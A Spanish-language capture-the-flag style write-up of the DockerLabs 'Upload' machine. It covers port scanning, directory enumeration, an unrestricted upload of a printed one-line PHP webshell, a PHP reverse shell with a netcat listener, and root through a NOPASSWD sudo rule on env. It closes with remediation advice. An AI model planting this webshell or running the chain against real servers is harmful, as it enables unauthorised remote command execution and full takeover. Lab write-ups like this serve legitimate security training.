# Reporte de Pentesting — Máquina "Upload" (DockerLabs)

| Campo | Detalle |
|---|---|
| **Plataforma** | DockerLabs |
| **Máquina** | Upload |
| **Dificultad** | Fácil |
| **Dirección IP objetivo** | 172.17.0.2 |
| **Tipo de prueba** | Caja negra (Black Box) |
| **Autor** | Salvador |

![Plataforma DockerLabs - Máquina Upload](../images/01-plataforma-dockerlabs-upload.png)

---

## Tabla de contenido

1. [Resumen ejecutivo](#resumen-ejecutivo)
2. [Alcance y objetivos](#alcance-y-objetivos)
3. [Herramientas utilizadas](#herramientas-utilizadas)
4. [Reconocimiento](#1-reconocimiento)
5. [Explotación — Webshell](#2-explotación--webshell)
6. [Escalada de privilegios](#3-escalada-de-privilegios)
7. [Conclusiones](#conclusiones)
8. [Recomendaciones](#recomendaciones)

---

## Resumen ejecutivo

Este informe documenta el proceso de explotación realizado sobre la máquina **"Upload"** del laboratorio DockerLabs, de dificultad **Fácil**. El objetivo del ejercicio fue identificar y explotar una vulnerabilidad de **subida de archivos sin restricción (Unrestricted File Upload)** que permitió desplegar una *webshell* en PHP, obtener ejecución remota de comandos (RCE) como el usuario `www-data`, y posteriormente escalar privilegios hasta `root` mediante un abuso de permisos `sudo`.

El compromiso completo del sistema se logró en tres fases: reconocimiento de servicios, explotación de la funcionalidad de carga de archivos y escalada de privilegios aprovechando una mala configuración de `sudo`.

## Alcance y objetivos

- Identificar los servicios expuestos por la máquina objetivo.
- Detectar y explotar vulnerabilidades en la aplicación web.
- Obtener una shell interactiva en el sistema.
- Escalar privilegios hasta obtener acceso como superusuario (`root`).
- Documentar el proceso completo con fines educativos y de certificación.

## Herramientas utilizadas

| Herramienta | Propósito |
|---|---|
| `nmap` | Escaneo de puertos y detección de servicios/versiones |
| `gobuster` | Enumeración de directorios y archivos web |
| Webshell en PHP | Ejecución remota de comandos |
| `pentesterMonkey` (`monkey.php`) | Reverse shell en PHP |
| `netcat (nc)` | Recepción de la conexión reversa |
| `sudo -l` / `env` | Escalada de privilegios |

Comenzamos lanzando el laboratorio en nuestro entorno local.

![Despliegue de la máquina en Docker](../images/02-despliegue-maquina-docker.png)

---

## 1. Reconocimiento

### 1.1 Escaneo de puertos

Se inició el proceso analizando los puertos de la máquina objetivo para identificar los protocolos y servicios disponibles:

```bash
sudo nmap -p- -sS -sC -sV -T5 -n -Pn -vvv 172.17.0.2
```

![Escaneo de puertos con nmap](../images/03-escaneo-nmap.png)

**Desglose del comando:**

| Parámetro | Función |
|---|---|
| `sudo` | Ejecuta el comando con privilegios de root, necesario para escaneos como `-sS` que requieren enviar y recibir paquetes crudos en la red. |
| `nmap` | Invoca la herramienta de escaneo y descubrimiento de red. |
| `-p-` | Escanea **todos los puertos TCP** (1–65535), en lugar de limitarse a los ~1000 más comunes. |
| `-sS` | Realiza un **TCP SYN scan** (*stealth / half-open scan*): envía un SYN y, si recibe SYN/ACK, determina que el puerto está abierto sin completar el *three-way handshake*. Es rápido y genera menos ruido que una conexión completa (`-sT`). |
| `-sC` | Ejecuta el conjunto de **scripts NSE** por defecto, obteniendo información adicional (banners, títulos HTTP, certificados, configuraciones comunes). |
| `-sV` | Activa la **detección de versión** del servicio en cada puerto abierto (p. ej. OpenSSH 8.9p1, Apache 2.4.54). |
| `-T5` | Plantilla de temporización más agresiva (*insane*): acelera el escaneo a costa de mayor ruido y posible pérdida de paquetes. |
| `-n` | Deshabilita la resolución inversa de DNS, acelerando el escaneo. |
| `-Pn` | Omite el descubrimiento de hosts (*no ping*), asumiendo que el objetivo está activo. Útil cuando ICMP/ARP está bloqueado. |
| `-vvv` | Modo muy verboso: muestra en tiempo real el progreso y los puertos descubiertos. |
| `172.17.0.2` | Dirección IP objetivo, típica de una red Docker por defecto (172.17.0.0/16). |

Con los resultados del escaneo se identificó que la máquina tiene el **puerto 80 (HTTP) en uso**.

![Resultado nmap - puerto 80 abierto](../images/04-resultado-nmap-puerto80.png)

### 1.2 Identificación de la aplicación web

Al acceder a la URL del servicio se observó que la página está construida sobre **PHP**.

![Página web inicial](../images/05-pagina-web-inicial.png)

![Evidencia de tecnología PHP](../images/06-evidencia-tecnologia-php.png)

---

## 2. Explotación — Webshell

### 2.1 Creación de la webshell

Se creó un archivo `.php` que actuaría como webshell, permitiendo ejecutar comandos del sistema operativo a través de peticiones HTTP:

![Creación de la webshell en nano](../images/07-creacion-webshell-nano.png)

```php
<?php
 echo "<pre>" . shell_exec($_REQUEST['cmd']) . "</pre>";
?>
```

**Anatomía del código:**

| Elemento | Descripción |
|---|---|
| `<?php ... ?>` | Delimitadores de apertura y cierre de PHP: indican al servidor que el contenido debe interpretarse como código. |
| `$_REQUEST['cmd']` | Superglobal de PHP que lee el parámetro `cmd` enviado por **GET** (`?cmd=id`) o **POST**, sin distinción. |
| `shell_exec(...)` | Ejecuta el comando recibido como instrucción de shell del sistema operativo y devuelve toda la salida estándar como cadena de texto. A diferencia de `system()`, no imprime directamente, sino que retorna el resultado para manipularlo. |
| `"<pre>" . ... . "</pre>"` | Concatena el resultado dentro de etiquetas HTML `<pre>`, preservando saltos de línea, tabulaciones y espacios tal como aparecen en la terminal. |
| `echo` | Envía la cadena HTML final como respuesta HTTP al cliente. |

Una vez creado el archivo, se procedió a subirlo a la aplicación.

![Subida de la webshell](../images/08-subida-webshell.png)

### 2.2 Enumeración de directorios

Para localizar la ruta donde queda alojado el archivo subido, se utilizó **gobuster**:

```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirb/common.txt -t 30
```

| Parámetro | Función |
|---|---|
| `dir` | Modo de enumeración de **directorios y archivos** (prueba rutas como `/admin`, `/uploads`, `/backup`, etc.). |
| `-u http://172.17.0.2` | Define la **URL base** del objetivo. |
| `-w /usr/share/wordlists/dirb/common.txt` | Diccionario (*wordlist*) con nombres frecuentes de rutas y archivos. |
| `-t 30` | Ajusta a 30 los **hilos concurrentes**, acelerando el proceso sin saturar en exceso el servicio. |

> **Opciones adicionales útiles:**
> - Buscar extensiones específicas (`.php`, `.html`, `.txt`): agregar `-x php,html,txt`.
> - Ajustar códigos de respuesta o evitar falsos positivos: `-b 404` o `--status-codes 200,204,301,302,307,401,403`.

![Resultado de gobuster - directorios encontrados](../images/09-gobuster-resultado-directorios.png)

Gracias a la enumeración se descubrió acceso a la ruta `/uploads`, donde se almacena todo el contenido subido por los usuarios.

![Directorio de uploads](../images/10-directorio-uploads.png)

Al ingresar a dicho directorio se confirmó que el archivo de la webshell ya se encontraba disponible en el servidor.

![Archivo subido en el servidor](../images/11-archivo-subido-servidor.png)

### 2.3 Ejecución remota de comandos

Al acceder a la webshell se observó un error visual, pero al ejecutar comandos desde la barra de direcciones (parámetro `cmd`) fue posible confirmar la **ejecución remota de comandos (RCE)**, validando la vulnerabilidad de la máquina.

![Ejecución de comandos mediante la webshell](../images/12-ejecucion-webshell.png)

---

## 3. Escalada de privilegios

### 3.1 Obtención de una shell interactiva

Con RCE confirmado, se subió un segundo script —el conocido **pentesterMonkey**— guardado como `monkey.php`, con el fin de obtener una shell interactiva (reverse shell) en lugar de ejecutar comandos uno a uno.

![Creación del archivo monkey.php](../images/13-creacion-monkey-php.png)

![Contenido de monkey.php](../images/14-contenido-monkey-php.png)

Una vez creado el archivo, se repitió el proceso de carga visto anteriormente, esta vez con `monkey.php`.

![Subida de monkey.php](../images/15-subida-monkey-php.png)

Antes de ejecutarlo desde `/uploads`, se dejó una sesión de escucha activa en la máquina atacante, en el puerto definido dentro del script de la reverse shell (en este caso, el **7777**):

```bash
sudo nc -nlvp 7777
```

| Parámetro | Función |
|---|---|
| `sudo` | Ejecuta el comando con privilegios de root (no siempre obligatorio en puertos altos, pero habitual en entornos de laboratorio). |
| `nc` | Invoca **Netcat**, utilidad para leer y escribir datos sobre conexiones TCP/UDP. |
| `-n` | No resuelve nombres de host ni DNS, agilizando la conexión. |
| `-l` | Modo **escucha** (*listen*): espera una conexión entrante en lugar de conectarse a un servidor remoto. |
| `-v` | Modo **verboso**: muestra información de estado en la terminal. |
| `-p 7777` | Especifica el **puerto TCP** en el que se mantendrá la escucha. |

Al ejecutar `monkey.php` desde el navegador, se recibió la conexión reversa en la terminal de escucha.

![Netcat en escucha / conexión recibida](../images/16-netcat-escucha-conexion.png)

![Shell recibida](../images/17-shell-recibida.png)

### 3.2 Enumeración de privilegios

Con acceso al sistema como `www-data`, se ejecutó `sudo -l` para identificar qué comandos podía ejecutar este usuario mediante `sudo`:

![Resultado de sudo -l](../images/18-sudo-l-resultado.png)

### 3.3 Escalada a root

El resultado reveló permisos `NOPASSWD` sobre el binario `/usr/bin/env`, lo que permitió escalar privilegios directamente a `root`:

```bash
sudo /usr/bin/env /bin/bash -p
```

| Parámetro | Función |
|---|---|
| `sudo` | Ejecuta el comando con privilegios de root; al tener `www-data` el permiso `NOPASSWD` sobre `/usr/bin/env`, no se solicita contraseña. |
| `/usr/bin/env` | Ejecutado como root, toma el siguiente argumento (`/bin/bash -p`) y lo lanza como un nuevo proceso heredando el contexto de root. |
| `/bin/bash` | Intérprete de comandos Bash que reemplaza a la shell restringida o básica actual (`sh`). |
| `-p` (*privileged mode*) | Indica a Bash que **no descarte los privilegios efectivos** (*effective UID/GID 0*) al iniciarse, asegurando que la sesión conserve los privilegios elevados. |

Como resultado, se obtuvo una shell con privilegios de **root**, completando el compromiso total del sistema.

![Privilegios de root obtenidos](../images/19-privilegios-root.png)

---

## Conclusiones

La máquina **Upload** presentó una cadena de vulnerabilidades típica de entornos de nivel introductorio:

1. **Subida de archivos sin validación**, que permitió cargar un archivo PHP ejecutable en el servidor.
2. **Ausencia de control de ejecución** sobre el directorio de archivos subidos (`/uploads`), lo que posibilitó invocar directamente la webshell.
3. **Mala configuración de `sudo`**, al permitir ejecutar `/usr/bin/env` sin contraseña, lo que habilitó una escalada trivial a `root`.

La combinación de estos tres fallos permitió comprometer la máquina por completo, desde el acceso inicial hasta el control total del sistema.

## Recomendaciones

- Validar y sanear las extensiones, el tipo MIME y el contenido real de los archivos subidos (no basarse únicamente en la extensión).
- Almacenar los archivos subidos fuera del *webroot*, o en un directorio sin permisos de ejecución (`noexec`).
- Restringir mediante listas blancas las extensiones permitidas y renombrar los archivos subidos con identificadores aleatorios.

